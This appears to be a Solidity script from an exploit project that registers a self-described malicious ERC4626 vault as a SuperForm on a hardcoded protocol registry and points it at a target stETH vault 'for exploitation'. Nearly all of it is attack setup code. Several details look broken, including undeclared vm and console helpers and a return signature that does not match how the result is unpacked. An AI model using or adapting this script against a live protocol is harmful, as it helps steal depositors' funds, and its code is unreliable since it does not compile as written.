// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "../../working_exploit/src/ERC4626CompliantVault.sol";

/**
 * @title RegisterVaultAsSuperform
 * @notice Register a malicious vault as a SuperForm
 * @dev Requires vault to be ERC4626 compliant and properly configured
 */
contract RegisterVaultAsSuperform {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;

    // Configure these addresses based on vault creation
    address VAULT_ADDRESS = vm.envOr("VAULT_ADDRESS", address(0));

    function run() external {
        require(VAULT_ADDRESS != address(0), "VAULT_ADDRESS not set");

        ERC4626CompliantVault vault = ERC4626CompliantVault(VAULT_ADDRESS);

        // Get protocol addresses
        ISuperRegistry registry = ISuperRegistry(SUPER_REGISTRY);
        address router = registry.getAddress(keccak256("SUPERFORM_ROUTER"));
        address superPositions = registry.getAddress(keccak256("SUPER_POSITIONS"));
        address factory = registry.getAddress(keccak256("SUPERFORM_FACTORY"));

        console.log("Registering vault as SuperForm...");
        console.log("Vault:", VAULT_ADDRESS);

        // Create superform
        ISuperformFactory(factory).createSuperform(1, VAULT_ADDRESS);
        (uint256 superformId, address superform) = ISuperformFactory(factory).getSuperform(0); // Get latest

        console.log("SuperForm created!");
        console.log("SuperForm ID:", superformId);
        console.log("SuperForm address:", superform);

        // Configure vault with SuperForm details
        vault.setRouter(router, superPositions, superformId);
        vault.setFactory(factory);

        // Set target vault for exploitation (stETH vault)
        uint256 TARGET_SUPERFORM_ID = 6277101737415753303494463254943603386773776006977025261621;
        vault.setAllSuperformIds([TARGET_SUPERFORM_ID]);

        console.log("Target SuperForm ID set:", TARGET_SUPERFORM_ID);
        console.log("Vault configured for SuperForm operations");

        // Output for use in other scripts
        console.log("=== REGISTRATION COMPLETE ===");
        console.log("SUPERFORM_ID=", superformId);
        console.log("SUPERFORM_ADDRESS=", superform);
    }
}

// Interfaces
interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperformFactory {
    function createSuperform(uint32 formImplementationId_, address vault_) external returns (uint256 superformId_, address superform_);
    function getSuperform(uint256 superformId) external view returns (address, uint32, uint64);
}